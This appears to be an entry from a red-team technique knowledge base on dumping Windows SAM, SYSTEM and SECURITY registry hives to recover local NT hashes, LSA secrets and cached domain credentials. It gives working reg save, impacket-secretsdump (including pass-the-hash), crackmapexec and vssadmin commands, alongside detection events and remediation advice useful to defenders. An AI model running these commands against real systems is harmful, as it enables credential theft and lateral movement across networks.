---
id: CA-SAM-HIVE-DUMP
title: "SAM/SYSTEM Registry Hive Dump (Local NT Hashes)"
category: credential-access
attack: ["T1003.002", "T1003.004", "T1003.005"]
platforms: ["windows"]
tags: ["impacket", "secretsdump", "sam", "bootkey", "crackmapexec"]
tools: ["impacket", "reg.exe", "crackmapexec", "mimikatz"]
risk: high
---
# SAM/SYSTEM Registry Hive Dump (Local NT Hashes)

> **ATT&CK:** T1003.002, T1003.004, T1003.005 · **Category:** Credential Access · **Platforms:** windows · **OPSEC risk:** high

## Overview

Local Windows account hashes are stored in the SAM registry hive, encrypted with a boot key derived from the SYSTEM hive; the SECURITY hive additionally holds LSA secrets and domain cached credentials (DCC2). With local admin/SYSTEM you save or remotely read these hives and decrypt them to recover local NT hashes, LSA secrets and cached domain creds. These feed pass-the-hash and local-admin reuse across a fleet when LAPS is absent.

## Commands

```bash
# Save the three hives locally (SYSTEM supplies the boot key, SECURITY has LSA secrets and DCC2).
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save & reg save HKLM\SECURITY security.save
# Decrypt the saved hives OFFLINE into NT hashes, LSA secrets and cached creds.
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
# Remote dump over the network (RemoteRegistry/admin shares).
impacket-secretsdump <DOMAIN>/<USER>:<PASSWORD>@<TARGET>
# Same, authenticating with pass-the-hash instead of a password.
impacket-secretsdump -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET>
# NetExec/CrackMapExec one-liner to pull the local SAM over SMB (nxc uses the same syntax).
crackmapexec smb <TARGET> -u <USER> -p <PASSWORD> --sam
# Create a Volume Shadow Copy to read the live/locked hives when reg save is blocked.
vssadmin create shadow /for=C:
```

## Detection & OPSEC

reg save writes hive files to disk (Sysmon EID 11 / FIM). Remote secretsdump is noisy: it authenticates (Security 4624 logon type 3, 4672 for admin), touches ADMIN$/C$ (5140/5145 file-share access), and by default starts the RemoteRegistry service and can install a temporary service (7045 service installed, Sysmon EID 13 registry writes). CrackMapExec/secretsdump have well-known SMB and behavioural signatures. A SACL on the SAM/SECURITY keys yields 4656/4663 object-access events. VSS creation is itself a flagged indicator (EID 8222 / vssadmin command line).

## Remediation

Deploy LAPS/Windows LAPS so every machine has a unique, rotated local admin password, neutralizing hash reuse. Enable Credential Guard and disable LM hash storage (NoLMHash). Disable or tightly restrict the RemoteRegistry service and limit who holds local admin via tiered administration. Monitor for 4624 type 3 + 4672 from unusual sources, 7045 service installs, access to ADMIN$, and vssadmin/Win32_ShadowCopy creation. Set SACLs on SAM/SECURITY and segment management traffic.

## References

- https://attack.mitre.org/techniques/T1003/002/
- https://github.com/fortra/impacket
- https://book.hacktricks.xyz/windows-hardening/stealing-credentials

